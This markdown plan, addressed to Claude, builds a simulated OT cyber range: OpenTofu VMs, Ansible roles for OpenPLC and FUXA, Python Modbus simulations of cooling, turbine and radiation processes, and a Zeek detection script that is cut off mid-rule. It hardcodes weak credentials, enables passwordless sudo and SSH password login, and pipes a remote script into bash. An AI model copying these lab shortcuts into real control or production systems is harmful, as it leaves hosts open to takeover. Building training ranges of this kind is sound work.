# OT Simulation Implementation Plan

> **For Claude:** REQUIRED SUB-SKILL: Use superpowers:executing-plans to implement this plan task-by-task.

**Goal:** Add OpenPLC and FUXA HMI to OT networks with process simulations, Zeek ICS monitoring, and attack scenarios.

**Architecture:** 5 new Rocky Linux VMs (3 PLCs, 2 HMIs) running OpenPLC and FUXA. Zeek with ICS plugins on existing SIEM for Modbus traffic analysis. Process simulations for cooling water, turbine auxiliaries, and radiation monitoring.

**Tech Stack:** OpenPLC Runtime v3, FUXA HMI, Zeek 6.x with Modbus plugin, pymodbus for attack scripts.

**Design Document:** `docs/plans/2026-01-15-ot-simulation-design.md`

---

## Task 1: OpenTofu - Cloud-Init for OpenPLC VMs

**Files:**
- Create: `opentofu/cloud-init/rocky-openplc.yaml`

**Step 1: Create cloud-init file**

```yaml
#cloud-config
# OpenPLC Runtime Cloud-Init for Rocky Linux 9

package_update: true
package_upgrade: false

packages:
  - git
  - python3
  - python3-pip
  - gcc
  - gcc-c++
  - make
  - cmake
  - curl
  - wget
  - vim
  - tmux

users:
  - name: cyberrange
    gecos: Cyber Range User
    groups: [wheel]
    shell: /bin/bash
    lock_passwd: false
    sudo: ALL=(ALL) NOPASSWD:ALL

write_files:
  - path: /etc/motd
    permissions: '0644'
    content: |
      =====================================
       ESN OT Network - PLC Simulator
       OpenPLC Runtime v3
      =====================================

runcmd:
  - echo 'cyberrange:Cyberrange123!' | chpasswd
  - sed -i 's/^PasswordAuthentication no/PasswordAuthentication yes/' /etc/ssh/sshd_config
  - systemctl restart sshd
  - timedatectl set-timezone America/New_York
  - firewall-cmd --permanent --add-port=502/tcp
  - firewall-cmd --permanent --add-port=8080/tcp
  - firewall-cmd --reload
  - echo "OpenPLC cloud-init complete" >> /var/log/cloud-init-output.log

final_message: "OpenPLC VM ready after $UPTIME seconds"
```

**Step 2: Commit**

```bash
git add opentofu/cloud-init/rocky-openplc.yaml
git commit -m "feat(opentofu): add cloud-init for OpenPLC VMs"
```

---

## Task 2: OpenTofu - Cloud-Init for FUXA HMI VMs

**Files:**
- Create: `opentofu/cloud-init/rocky-fuxa.yaml`

**Step 1: Create cloud-init file**

```yaml
#cloud-config
# FUXA HMI Cloud-Init for Rocky Linux 9

package_update: true
package_upgrade: false

packages:
  - git
  - curl
  - wget
  - vim
  - tmux

users:
  - name: cyberrange
    gecos: Cyber Range User
    groups: [wheel]
    shell: /bin/bash
    lock_passwd: false
    sudo: ALL=(ALL) NOPASSWD:ALL

write_files:
  - path: /etc/motd
    permissions: '0644'
    content: |
      =====================================
       ESN OT Network - HMI Station
       FUXA SCADA/HMI
      =====================================

runcmd:
  - echo 'cyberrange:Cyberrange123!' | chpasswd
  - sed -i 's/^PasswordAuthentication no/PasswordAuthentication yes/' /etc/ssh/sshd_config
  - systemctl restart sshd
  - timedatectl set-timezone America/New_York
  - curl -fsSL https://rpm.nodesource.com/setup_20.x | bash -
  - dnf install -y nodejs
  - firewall-cmd --permanent --add-port=1881/tcp
  - firewall-cmd --reload
  - echo "FUXA cloud-init complete" >> /var/log/cloud-init-output.log

final_message: "FUXA HMI VM ready after $UPTIME seconds"
```

**Step 2: Commit**

```bash
git add opentofu/cloud-init/rocky-fuxa.yaml
git commit -m "feat(opentofu): add cloud-init for FUXA HMI VMs"
```

---

## Task 3: OpenTofu - Seneca Falls PLC and HMI VMs

**Files:**
- Modify: `opentofu/seneca-falls.tf` (append after line 280)

**Step 1: Add PLC and HMI resources**

Append to `opentofu/seneca-falls.tf`:

```hcl
# =============================================================================
# OT Simulation - PLCs and HMIs
# =============================================================================

# ESN-SF-PLC01 - Cooling Water System PLC
resource "openstack_compute_instance_v2" "sf_plc01" {
  name        = "ESN-SF-PLC01"
  image_id    = data.openstack_images_image_v2.rocky9.id
  flavor_name = var.linux_flavor
  key_pair    = var.keypair
  user_data   = file("${path.module}/cloud-init/rocky-openplc.yaml")

  network {
    uuid        = openstack_networking_network_v2.sf.id
    fixed_ip_v4 = "10.10.20.61"
  }

  block_device {
    uuid                  = data.openstack_images_image_v2.rocky9.id
    source_type           = "image"
    destination_type      = "volume"
    volume_size           = var.linux_volume_size
    boot_index            = 0
    delete_on_termination = true
  }

  tags = [
    "project:scram",
    "environment:${var.environment}",
    "managed_by:opentofu",
    "site:seneca-falls",
    "role:plc",
    "os:rocky9",
    "process:cooling"
  ]

  depends_on = [openstack_networking_router_interface_v2.sf]
}

resource "openstack_networking_floatingip_v2" "sf_plc01" {
  pool = var.external_network
}

resource "openstack_compute_floatingip_associate_v2" "sf_plc01" {
  floating_ip = openstack_networking_floatingip_v2.sf_plc01.address
  instance_id = openstack_compute_instance_v2.sf_plc01.id
}

# ESN-SF-PLC02 - Turbine Auxiliaries PLC
resource "openstack_compute_instance_v2" "sf_plc02" {
  name        = "ESN-SF-PLC02"
  image_id    = data.openstack_images_image_v2.rocky9.id
  flavor_name = var.linux_flavor
  key_pair    = var.keypair
  user_data   = file("${path.module}/cloud-init/rocky-openplc.yaml")

  network {
    uuid        = openstack_networking_network_v2.sf.id
    fixed_ip_v4 = "10.10.20.62"
  }

  block_device {
    uuid                  = data.openstack_images_image_v2.rocky9.id
    source_type           = "image"
    destination_type      = "volume"
    volume_size           = var.linux_volume_size
    boot_index            = 0
    delete_on_termination = true
  }

  tags = [
    "project:scram",
    "environment:${var.environment}",
    "managed_by:opentofu",
    "site:seneca-falls",
    "role:plc",
    "os:rocky9",
    "process:turbine"
  ]

  depends_on = [openstack_networking_router_interface_v2.sf]
}

resource "openstack_networking_floatingip_v2" "sf_plc02" {
  pool = var.external_network
}

resource "openstack_compute_floatingip_associate_v2" "sf_plc02" {
  floating_ip = openstack_networking_floatingip_v2.sf_plc02.address
  instance_id = openstack_compute_instance_v2.sf_plc02.id
}

# ESN-SF-HMI02 - FUXA HMI for Seneca Falls
resource "openstack_compute_instance_v2" "sf_hmi02" {
  name        = "ESN-SF-HMI02"
  image_id    = data.openstack_images_image_v2.rocky9.id
  flavor_name = var.linux_flavor
  key_pair    = var.keypair
  user_data   = file("${path.module}/cloud-init/rocky-fuxa.yaml")

  network {
    uuid        = openstack_networking_network_v2.sf.id
    fixed_ip_v4 = "10.10.20.63"
  }

  block_device {
    uuid                  = data.openstack_images_image_v2.rocky9.id
    source_type           = "image"
    destination_type      = "volume"
    volume_size           = var.linux_volume_size
    boot_index            = 0
    delete_on_termination = true
  }

  tags = [
    "project:scram",
    "environment:${var.environment}",
    "managed_by:opentofu",
    "site:seneca-falls",
    "role:hmi",
    "os:rocky9"
  ]

  depends_on = [openstack_networking_router_interface_v2.sf]
}

resource "openstack_networking_floatingip_v2" "sf_hmi02" {
  pool = var.external_network
}

resource "openstack_compute_floatingip_associate_v2" "sf_hmi02" {
  floating_ip = openstack_networking_floatingip_v2.sf_hmi02.address
  instance_id = openstack_compute_instance_v2.sf_hmi02.id
}
```

**Step 2: Commit**

```bash
git add opentofu/seneca-falls.tf
git commit -m "feat(opentofu): add Seneca Falls PLC and HMI VMs"
```

---

## Task 4: OpenTofu - Mohawk Ridge PLC and HMI VMs

**Files:**
- Modify: `opentofu/mohawk-ridge.tf` (append after existing content)

**Step 1: Add PLC and HMI resources**

Append to `opentofu/mohawk-ridge.tf`:

```hcl
# =============================================================================
# OT Simulation - PLCs and HMIs
# =============================================================================

# ESN-MR-PLC01 - Radiation Monitoring PLC
resource "openstack_compute_instance_v2" "mr_plc01" {
  name        = "ESN-MR-PLC01"
  image_id    = data.openstack_images_image_v2.rocky9.id
  flavor_name = var.linux_flavor
  key_pair    = var.keypair
  user_data   = file("${path.module}/cloud-init/rocky-openplc.yaml")

  network {
    uuid        = openstack_networking_network_v2.mr.id
    fixed_ip_v4 = "10.10.30.61"
  }

  block_device {
    uuid                  = data.openstack_images_image_v2.rocky9.id
    source_type           = "image"
    destination_type      = "volume"
    volume_size           = var.linux_volume_size
    boot_index            = 0
    delete_on_termination = true
  }

  tags = [
    "project:scram",
    "environment:${var.environment}",
    "managed_by:opentofu",
    "site:mohawk-ridge",
    "role:plc",
    "os:rocky9",
    "process:radiation"
  ]

  depends_on = [openstack_networking_router_interface_v2.mr]
}

resource "openstack_networking_floatingip_v2" "mr_plc01" {
  pool = var.external_network
}

resource "openstack_compute_floatingip_associate_v2" "mr_plc01" {
  floating_ip = openstack_networking_floatingip_v2.mr_plc01.address
  instance_id = openstack_compute_instance_v2.mr_plc01.id
}

# ESN-MR-HMI02 - FUXA HMI for Mohawk Ridge
resource "openstack_compute_instance_v2" "mr_hmi02" {
  name        = "ESN-MR-HMI02"
  image_id    = data.openstack_images_image_v2.rocky9.id
  flavor_name = var.linux_flavor
  key_pair    = var.keypair
  user_data   = file("${path.module}/cloud-init/rocky-fuxa.yaml")

  network {
    uuid        = openstack_networking_network_v2.mr.id
    fixed_ip_v4 = "10.10.30.62"
  }

  block_device {
    uuid                  = data.openstack_images_image_v2.rocky9.id
    source_type           = "image"
    destination_type      = "volume"
    volume_size           = var.linux_volume_size
    boot_index            = 0
    delete_on_termination = true
  }

  tags = [
    "project:scram",
    "environment:${var.environment}",
    "managed_by:opentofu",
    "site:mohawk-ridge",
    "role:hmi",
    "os:rocky9"
  ]

  depends_on = [openstack_networking_router_interface_v2.mr]
}

resource "openstack_networking_floatingip_v2" "mr_hmi02" {
  pool = var.external_network
}

resource "openstack_compute_floatingip_associate_v2" "mr_hmi02" {
  floating_ip = openstack_networking_floatingip_v2.mr_hmi02.address
  instance_id = openstack_compute_instance_v2.mr_hmi02.id
}
```

**Step 2: Commit**

```bash
git add opentofu/mohawk-ridge.tf
git commit -m "feat(opentofu): add Mohawk Ridge PLC and HMI VMs"
```

---

## Task 5: OpenTofu - Update Outputs for New VMs

**Files:**
- Modify: `opentofu/outputs.tf`

**Step 1: Add OT simulation outputs**

Add new section to `outputs.tf` after `sf_hosts` output (around line 100):

```hcl
# =============================================================================
# OT Simulation Hosts
# =============================================================================

output "ot_plcs" {
  description = "OT PLC simulation hosts"
  value = {
    "ESN-SF-PLC01" = {
      internal_ip = "10.10.20.61"
      floating_ip = openstack_networking_floatingip_v2.sf_plc01.address
      role        = "plc"
      process     = "cooling"
      site        = "seneca-falls"
    }
    "ESN-SF-PLC02" = {
      internal_ip = "10.10.20.62"
      floating_ip = openstack_networking_floatingip_v2.sf_plc02.address
      role        = "plc"
      process     = "turbine"
      site        = "seneca-falls"
    }
    "ESN-MR-PLC01" = {
      internal_ip = "10.10.30.61"
      floating_ip = openstack_networking_floatingip_v2.mr_plc01.address
      role        = "plc"
      process     = "radiation"
      site        = "mohawk-ridge"
    }
  }
}

output "ot_hmis" {
  description = "OT HMI hosts"
  value = {
    "ESN-SF-HMI02" = {
      internal_ip = "10.10.20.63"
      floating_ip = openstack_networking_floatingip_v2.sf_hmi02.address
      role        = "hmi"
      site        = "seneca-falls"
    }
    "ESN-MR-HMI02" = {
      internal_ip = "10.10.30.62"
      floating_ip = openstack_networking_floatingip_v2.mr_hmi02.address
      role        = "hmi"
      site        = "mohawk-ridge"
    }
  }
}
```

**Step 2: Commit**

```bash
git add opentofu/outputs.tf
git commit -m "feat(opentofu): add outputs for OT simulation VMs"
```

---

## Task 6: Ansible - OpenPLC Role Structure

**Files:**
- Create: `ansible/roles/openplc/tasks/main.yml`
- Create: `ansible/roles/openplc/handlers/main.yml`
- Create: `ansible/roles/openplc/defaults/main.yml`

**Step 1: Create defaults**

```yaml
# ansible/roles/openplc/defaults/main.yml
---
openplc_version: "v3"
openplc_install_dir: /opt/OpenPLC_v3
openplc_modbus_port: 502
openplc_webui_port: 8080
openplc_user: openplc
openplc_password: openplc
```

**Step 2: Create handlers**

```yaml
# ansible/roles/openplc/handlers/main.yml
---
- name: Restart OpenPLC
  ansible.builtin.systemd:
    name: openplc
    state: restarted
    daemon_reload: true
```

**Step 3: Create main tasks**

```yaml
# ansible/roles/openplc/tasks/main.yml
---
- name: Install build dependencies
  ansible.builtin.dnf:
    name:
      - git
      - python3
      - python3-pip
      - python3-devel
      - gcc
      - gcc-c++
      - make
      - cmake
      - sqlite
      - sqlite-devel
    state: present

- name: Clone OpenPLC repository
  ansible.builtin.git:
    repo: https://github.com/thiagoralves/OpenPLC_v3.git
    dest: "{{ openplc_install_dir }}"
    version: "{{ openplc_version }}"
    force: true

- name: Run OpenPLC install script
  ansible.builtin.shell: |
    cd {{ openplc_install_dir }}
    ./install.sh linux
  args:
    creates: "{{ openplc_install_dir }}/webserver/openplc.db"
  register: openplc_install

- name: Create OpenPLC systemd service
  ansible.builtin.copy:
    dest: /etc/systemd/system/openplc.service
    mode: '0644'
    content: |
      [Unit]
      Description=OpenPLC Runtime
      After=network.target

      [Service]
      Type=simple
      User=root
      WorkingDirectory={{ openplc_install_dir }}/webserver
      ExecStart=/usr/bin/python3 {{ openplc_install_dir }}/webserver/webserver.py
      Restart=always
      RestartSec=5

      [Install]
      WantedBy=multi-user.target
  notify: Restart OpenPLC

- name: Enable and start OpenPLC service
  ansible.builtin.systemd:
    name: openplc
    enabled: true
    state: started
    daemon_reload: true
```

**Step 4: Commit**

```bash
git add ansible/roles/openplc/
git commit -m "feat(ansible): add OpenPLC role"
```

---

## Task 7: Ansible - FUXA Role Structure

**Files:**
- Create: `ansible/roles/fuxa/tasks/main.yml`
- Create: `ansible/roles/fuxa/handlers/main.yml`
- Create: `ansible/roles/fuxa/defaults/main.yml`

**Step 1: Create defaults**

```yaml
# ansible/roles/fuxa/defaults/main.yml
---
fuxa_install_dir: /opt/fuxa
fuxa_port: 1881
fuxa_user: admin
fuxa_password: admin
```

**Step 2: Create handlers**

```yaml
# ansible/roles/fuxa/handlers/main.yml
---
- name: Restart FUXA
  ansible.builtin.systemd:
    name: fuxa
    state: restarted
    daemon_reload: true
```

**Step 3: Create main tasks**

```yaml
# ansible/roles/fuxa/tasks/main.yml
---
- name: Check if Node.js is installed
  ansible.builtin.command: node --version
  register: node_check
  failed_when: false
  changed_when: false

- name: Install Node.js 20.x repository
  ansible.builtin.shell: |
    curl -fsSL https://rpm.nodesource.com/setup_20.x | bash -
  args:
    creates: /etc/yum.repos.d/nodesource-el9.repo
  when: node_check.rc != 0

- name: Install Node.js
  ansible.builtin.dnf:
    name: nodejs
    state: present

- name: Create FUXA directory
  ansible.builtin.file:
    path: "{{ fuxa_install_dir }}"
    state: directory
    mode: '0755'

- name: Install FUXA via npm
  community.general.npm:
    name: "@phrynaea/fuxa-server"
    global: true
    state: present

- name: Create FUXA systemd service
  ansible.builtin.copy:
    dest: /etc/systemd/system/fuxa.service
    mode: '0644'
    content: |
      [Unit]
      Description=FUXA SCADA/HMI Server
      After=network.target

      [Service]
      Type=simple
      User=root
      WorkingDirectory={{ fuxa_install_dir }}
      ExecStart=/usr/bin/fuxa-server -p {{ fuxa_port }} -d {{ fuxa_install_dir }}/data
      Restart=always
      RestartSec=5
      Environment=NODE_ENV=production

      [Install]
      WantedBy=multi-user.target
  notify: Restart FUXA

- name: Create FUXA data directory
  ansible.builtin.file:
    path: "{{ fuxa_install_dir }}/data"
    state: directory
    mode: '0755'

- name: Enable and start FUXA service
  ansible.builtin.systemd:
    name: fuxa
    enabled: true
    state: started
    daemon_reload: true
```

**Step 4: Commit**

```bash
git add ansible/roles/fuxa/
git commit -m "feat(ansible): add FUXA HMI role"
```

---

## Task 8: Ansible - OT Simulation Role (Process Scripts)

**Files:**
- Create: `ansible/roles/ot_simulation/tasks/main.yml`
- Create: `ansible/roles/ot_simulation/defaults/main.yml`
- Create: `ansible/roles/ot_simulation/files/cooling_sim.py`
- Create: `ansible/roles/ot_simulation/files/turbine_sim.py`
- Create: `ansible/roles/ot_simulation/files/radiation_sim.py`

**Step 1: Create defaults**

```yaml
# ansible/roles/ot_simulation/defaults/main.yml
---
ot_simulation_dir: /opt/ot-simulation
ot_process_type: "cooling"  # cooling, turbine, or radiation
```

**Step 2: Create cooling simulation script**

```python
#!/usr/bin/env python3
# ansible/roles/ot_simulation/files/cooling_sim.py
"""
Cooling Water System Simulation for OpenPLC
Simulates primary cooling loop for turbine condenser.
"""

import time
import random
import struct
from pymodbus.client import ModbusTcpClient
from pymodbus.constants import Endian
from pymodbus.payload import BinaryPayloadBuilder, BinaryPayloadDecoder

# Modbus server (OpenPLC)
MODBUS_HOST = "127.0.0.1"
MODBUS_PORT = 502

# Register map
# Holding Registers (read/write)
REG_INLET_TEMP = 0      # Inlet temperature (°F) - 2 registers for float
REG_OUTLET_TEMP = 2     # Outlet temperature (°F)
REG_FLOW_RATE = 4       # Flow rate (GPM)
REG_PUMP1_SPEED = 6     # Pump 1 speed (%)
REG_PUMP2_SPEED = 8     # Pump 2 speed (%)

# Coils (discrete outputs)
COIL_PUMP1_RUN = 0      # Pump 1 running
COIL_PUMP2_RUN = 1      # Pump 2 running
COIL_INLET_VALVE = 2    # Inlet valve open
COIL_OUTLET_VALVE = 3   # Outlet valve open

# Process parameters
NORMAL_INLET_TEMP = 65.0
NORMAL_OUTLET_TEMP = 95.0
NORMAL_FLOW_RATE = 10000.0
MAX_TEMP = 150.0

class CoolingSimulation:
    def __init__(self):
        self.client = None
        self.inlet_temp = NORMAL_INLET_TEMP
        self.outlet_temp = NORMAL_OUTLET_TEMP
        self.flow_rate = NORMAL_FLOW_RATE
        self.pump1_speed = 75.0
        self.pump2_speed = 0.0
        self.pump1_running = True
        self.pump2_running = False
        self.inlet_valve = True
        self.outlet_valve = True

    def connect(self):
        self.client = ModbusTcpClient(MODBUS_HOST, port=MODBUS_PORT)
        return self.client.connect()

    def write_float(self, address, value):
        builder = BinaryPayloadBuilder(byteorder=Endian.BIG, wordorder=Endian.BIG)
        builder.add_32bit_float(value)
        payload = builder.to_registers()
        self.client.write_registers(address, payload)

    def read_coils(self):
        result = self.client.read_coils(0, 4)
        if result.isError():
            return
        self.pump1_running = result.bits[COIL_PUMP1_RUN]
        self.pump2_running = result.bits[COIL_PUMP2_RUN]
        self.inlet_valve = result.bits[COIL_INLET_VALVE]
        self.outlet_valve = result.bits[COIL_OUTLET_VALVE]

    def simulate_step(self):
        # Read current coil states (commands from HMI)
        self.read_coils()

        # Calculate flow based on pump and valve states
        total_pump = 0.0
        if self.pump1_running:
            total_pump += self.pump1_speed
        if self.pump2_running:
            total_pump += self.pump2_speed

        valve_factor = 1.0
        if not self.inlet_valve or not self.outlet_valve:
            valve_factor = 0.1  # Severely restricted flow

        self.flow_rate = (total_pump / 100.0) * NORMAL_FLOW_RATE * valve_factor

        # Temperature rises if flow is reduced
        if self.flow_rate < NORMAL_FLOW_RATE * 0.5:
            self.outlet_temp += 0.5  # Temperature rising
        else:
            # Return to normal
            self.outlet_temp = max(NORMAL_OUTLET_TEMP, self.outlet_temp - 0.2)

        # Add some noise
        self.inlet_temp = NORMAL_INLET_TEMP + random.uniform(-2, 2)
        self.outlet_temp = min(MAX_TEMP, self.outlet_temp + random.uniform(-1, 1))
        self.flow_rate += random.uniform(-100, 100)

        # Write values to Modbus registers
        self.write_float(REG_INLET_TEMP, self.inlet_temp)
        self.write_float(REG_OUTLET_TEMP, self.outlet_temp)
        self.write_float(REG_FLOW_RATE, self.flow_rate)
        self.write_float(REG_PUMP1_SPEED, self.pump1_speed if self.pump1_running else 0)
        self.write_float(REG_PUMP2_SPEED, self.pump2_speed if self.pump2_running else 0)

    def run(self):
        if not self.connect():
            print("Failed to connect to Modbus server")
            return

        print("Cooling Water Simulation Started")
        print(f"Modbus: {MODBUS_HOST}:{MODBUS_PORT}")

        # Initialize coils to safe state
        self.client.write_coil(COIL_PUMP1_RUN, True)
        self.client.write_coil(COIL_PUMP2_RUN, False)
        self.client.write_coil(COIL_INLET_VALVE, True)
        self.client.write_coil(COIL_OUTLET_VALVE, True)

        while True:
            try:
                self.simulate_step()
                time.sleep(1)
            except KeyboardInterrupt:
                break
            except Exception as e:
                print(f"Simulation error: {e}")
                time.sleep(5)
                self.connect()

        self.client.close()

if __name__ == "__main__":
    sim = CoolingSimulation()
    sim.run()
```

**Step 3: Create turbine simulation script**

```python
#!/usr/bin/env python3
# ansible/roles/ot_simulation/files/turbine_sim.py
"""
Turbine Auxiliaries Simulation for OpenPLC
Monitors turbine bearing health and lube oil system.
"""

import time
import random
from pymodbus.client import ModbusTcpClient
from pymodbus.constants import Endian
from pymodbus.payload import BinaryPayloadBuilder

MODBUS_HOST = "127.0.0.1"
MODBUS_PORT = 502

# Holding Registers
REG_BEARING1_TEMP = 0   # Bearing 1 temperature (°F)
REG_BEARING2_TEMP = 2   # Bearing 2 temperature (°F)
REG_LUBE_PRESSURE = 4   # Lube oil pressure (PSI)
REG_LUBE_TEMP = 6       # Lube oil temperature (°F)
REG_TURBINE_SPEED = 8   # Turbine speed (RPM)

# Coils
COIL_LUBE_PUMP = 0      # Main lube oil pump
COIL_BACKUP_PUMP = 1    # Backup pump
COIL_TRIP = 2           # Trip signal

# Normal values
NORMAL_BEARING_TEMP = 160.0
NORMAL_LUBE_PRESSURE = 30.0
NORMAL_LUBE_TEMP = 120.0
NORMAL_SPEED = 1800.0

class TurbineSimulation:
    def __init__(self):
        self.client = None
        self.bearing1_temp = NORMAL_BEARING_TEMP
        self.bearing2_temp = NORMAL_BEARING_TEMP
        self.lube_pressure = NORMAL_LUBE_PRESSURE
        self.lube_temp = NORMAL_LUBE_TEMP
        self.speed = NORMAL_SPEED
        self.lube_pump = True
        self.backup_pump = False
        self.trip = False

    def connect(self):
        self.client = ModbusTcpClient(MODBUS_HOST, port=MODBUS_PORT)
        return self.client.connect()

    def write_float(self, address, value):
        builder = BinaryPayloadBuilder(byteorder=Endian.BIG, wordorder=Endian.BIG)
        builder.add_32bit_float(value)
        payload = builder.to_registers()
        self.client.write_registers(address, payload)

    def read_coils(self):
        result = self.client.read_coils(0, 3)
        if result.isError():
            return
        self.lube_pump = result.bits[COIL_LUBE_PUMP]
        self.backup_pump = result.bits[COIL_BACKUP_PUMP]
        self.trip = result.bits[COIL_TRIP]

    def simulate_step(self):
        self.read_coils()

        # Calculate lube oil pressure based on pumps
        if self.lube_pump or self.backup_pump:
            self.lube_pressure = NORMAL_LUBE_PRESSURE + random.uniform(-2, 2)
        else:
            self.lube_pressure = max(0, self.lube_pressure - 2)

        # Bearing temps rise without lubrication
        if self.lube_pressure < 20:
            self.bearing1_temp += 1.0
            self.bearing2_temp += 0.8
        else:
            self.bearing1_temp = max(NORMAL_BEARING_TEMP, self.bearing1_temp - 0.5)
            self.bearing2_temp = max(NORMAL_BEARING_TEMP, self.bearing2_temp - 0.5)

        # Speed affected by trip
        if self.trip:
            self.speed = max(0, self.speed - 50)
        else:
            self.speed = NORMAL_SPEED + random.uniform(-5, 5)

        # Add noise
        self.bearing1_temp += random.uniform(-1, 1)
        self.bearing2_temp += random.uniform(-1, 1)
        self.lube_temp = NORMAL_LUBE_TEMP + random.uniform(-3, 3)

        # Write to registers
        self.write_float(REG_BEARING1_TEMP, self.bearing1_temp)
        self.write_float(REG_BEARING2_TEMP, self.bearing2_temp)
        self.write_float(REG_LUBE_PRESSURE, self.lube_pressure)
        self.write_float(REG_LUBE_TEMP, self.lube_temp)
        self.write_float(REG_TURBINE_SPEED, self.speed)

    def run(self):
        if not self.connect():
            print("Failed to connect to Modbus server")
            return

        print("Turbine Auxiliaries Simulation Started")

        # Initialize
        self.client.write_coil(COIL_LUBE_PUMP, True)
        self.client.write_coil(COIL_BACKUP_PUMP, False)
        self.client.write_coil(COIL_TRIP, False)

        while True:
            try:
                self.simulate_step()
                time.sleep(1)
            except KeyboardInterrupt:
                break
            except Exception as e:
                print(f"Simulation error: {e}")
                time.sleep(5)
                self.connect()

        self.client.close()

if __name__ == "__main__":
    sim = TurbineSimulation()
    sim.run()
```

**Step 4: Create radiation simulation script**

```python
#!/usr/bin/env python3
# ansible/roles/ot_simulation/files/radiation_sim.py
"""
Radiation Monitoring Simulation for OpenPLC
Area radiation monitors for fuel handling building.
"""

import time
import random
from pymodbus.client import ModbusTcpClient
from pymodbus.constants import Endian
from pymodbus.payload import BinaryPayloadBuilder

MODBUS_HOST = "127.0.0.1"
MODBUS_PORT = 502

# Holding Registers
REG_AREA1 = 0           # Area monitor 1 (mR/hr)
REG_AREA2 = 2           # Area monitor 2 (mR/hr)
REG_STACK = 4           # Stack monitor (mR/hr)
REG_EFFLUENT = 6        # Effluent rate (CFM)

# Coils
COIL_AREA1_ALARM = 0    # Area 1 high alarm
COIL_AREA2_ALARM = 1    # Area 2 high alarm
COIL_STACK_ALARM = 2    # Stack high alarm
COIL_EVAC = 3           # Evacuation signal

# Normal values
NORMAL_AREA = 0.5       # mR/hr
NORMAL_STACK = 0.1      # mR/hr
NORMAL_EFFLUENT = 1500  # CFM
AREA_ALARM_SETPOINT = 5.0
STACK_ALARM_SETPOINT = 2.0

class RadiationSimulation:
    def __init__(self):
        self.client = None
        self.area1 = NORMAL_AREA
        self.area2 = NORMAL_AREA
        self.stack = NORMAL_STACK
        self.effluent = NORMAL_EFFLUENT

    def connect(self):
        self.client = ModbusTcpClient(MODBUS_HOST, port=MODBUS_PORT)
        return self.client.connect()

    def write_float(self, address, value):
        builder = BinaryPayloadBuilder(byteorder=Endian.BIG, wordorder=Endian.BIG)
        builder.add_32bit_float(value)
        payload = builder.to_registers()
        self.client.write_registers(address, payload)

    def simulate_step(self):
        # Normal background with occasional small spikes
        self.area1 = NORMAL_AREA + random.uniform(-0.1, 0.3)
        self.area2 = NORMAL_AREA + random.uniform(-0.1, 0.3)
        self.stack = NORMAL_STACK + random.uniform(-0.02, 0.05)
        self.effluent = NORMAL_EFFLUENT + random.uniform(-50, 50)

        # Ensure non-negative
        self.area1 = max(0.01, self.area1)
        self.area2 = max(0.01, self.area2)
        self.stack = max(0.001, self.stack)

        # Write to registers
        self.write_float(REG_AREA1, self.area1)
        self.write_float(REG_AREA2, self.area2)
        self.write_float(REG_STACK, self.stack)
        self.write_float(REG_EFFLUENT, self.effluent)

        # Update alarm coils based on readings
        self.client.write_coil(COIL_AREA1_ALARM, self.area1 > AREA_ALARM_SETPOINT)
        self.client.write_coil(COIL_AREA2_ALARM, self.area2 > AREA_ALARM_SETPOINT)
        self.client.write_coil(COIL_STACK_ALARM, self.stack > STACK_ALARM_SETPOINT)

    def run(self):
        if not self.connect():
            print("Failed to connect to Modbus server")
            return

        print("Radiation Monitoring Simulation Started")

        # Initialize alarms off
        self.client.write_coil(COIL_AREA1_ALARM, False)
        self.client.write_coil(COIL_AREA2_ALARM, False)
        self.client.write_coil(COIL_STACK_ALARM, False)
        self.client.write_coil(COIL_EVAC, False)

        while True:
            try:
                self.simulate_step()
                time.sleep(1)
            except KeyboardInterrupt:
                break
            except Exception as e:
                print(f"Simulation error: {e}")
                time.sleep(5)
                self.connect()

        self.client.close()

if __name__ == "__main__":
    sim = RadiationSimulation()
    sim.run()
```

**Step 5: Create main tasks**

```yaml
# ansible/roles/ot_simulation/tasks/main.yml
---
- name: Install pymodbus
  ansible.builtin.pip:
    name: pymodbus
    state: present

- name: Create OT simulation directory
  ansible.builtin.file:
    path: "{{ ot_simulation_dir }}"
    state: directory
    mode: '0755'

- name: Copy simulation script
  ansible.builtin.copy:
    src: "{{ ot_process_type }}_sim.py"
    dest: "{{ ot_simulation_dir }}/simulation.py"
    mode: '0755'

- name: Create simulation systemd service
  ansible.builtin.copy:
    dest: /etc/systemd/system/ot-simulation.service
    mode: '0644'
    content: |
      [Unit]
      Description=OT Process Simulation
      After=network.target openplc.service
      Requires=openplc.service

      [Service]
      Type=simple
      User=root
      WorkingDirectory={{ ot_simulation_dir }}
      ExecStart=/usr/bin/python3 {{ ot_simulation_dir }}/simulation.py
      Restart=always
      RestartSec=10

      [Install]
      WantedBy=multi-user.target

- name: Enable and start simulation service
  ansible.builtin.systemd:
    name: ot-simulation
    enabled: true
    state: started
    daemon_reload: true
```

**Step 6: Commit**

```bash
git add ansible/roles/ot_simulation/
git commit -m "feat(ansible): add OT simulation role with process scripts"
```

---

## Task 9: Ansible - Zeek ICS Role

**Files:**
- Create: `ansible/roles/zeek_ics/tasks/main.yml`
- Create: `ansible/roles/zeek_ics/handlers/main.yml`
- Create: `ansible/roles/zeek_ics/defaults/main.yml`
- Create: `ansible/roles/zeek_ics/templates/local.zeek.j2`

**Step 1: Create defaults**

```yaml
# ansible/roles/zeek_ics/defaults/main.yml
---
zeek_version: "6.0"
zeek_interface: "eth1"
zeek_log_dir: /var/log/zeek
zeek_spool_dir: /var/spool/zeek
```

**Step 2: Create handlers**

```yaml
# ansible/roles/zeek_ics/handlers/main.yml
---
- name: Restart Zeek
  ansible.builtin.shell: |
    zeekctl deploy
  args:
    executable: /bin/bash
```

**Step 3: Create local.zeek template**

```jinja2
# ansible/roles/zeek_ics/templates/local.zeek.j2
# Zeek local configuration for ICS monitoring

@load base/protocols/modbus
@load policy/protocols/modbus/known-masters-slaves

# Log all Modbus traffic
redef Modbus::log_all_commands = T;

# Custom notice for suspicious Modbus activity
module OTMonitor;

export {
    redef enum Notice::Type += {
        Modbus_Write_From_Unknown,
        Modbus_Function_Code_Scan,
        PLC_Connection_From_Untrusted,
    };
}

# Known HMI IPs (trusted Modbus masters)
global known_hmis: set[addr] = {
    10.10.20.63,  # ESN-SF-HMI02
    10.10.30.62,  # ESN-MR-HMI02
};

# Red team network (untrusted)
global redteam_net: subnet = 10.10.99.0/24;

event modbus_write_single_coil_request(c: connection, headers: ModbusHeaders, address: count, value: bool) {
    if (c$id$orig_h !in known_hmis) {
        NOTICE([
            $note=Modbus_Write_From_Unknown,
            $conn=c,
            $msg=fmt("Modbus write from non-HMI: %s -> %s", c$id$orig_h, c$id$resp_h),
            $identifier=cat(c$id$orig_h)
        ]);
    }
}

event modbus_write_multiple_coils_request(c: connection, headers: ModbusHeaders, start_address: count, coils: ModbusCoils) {
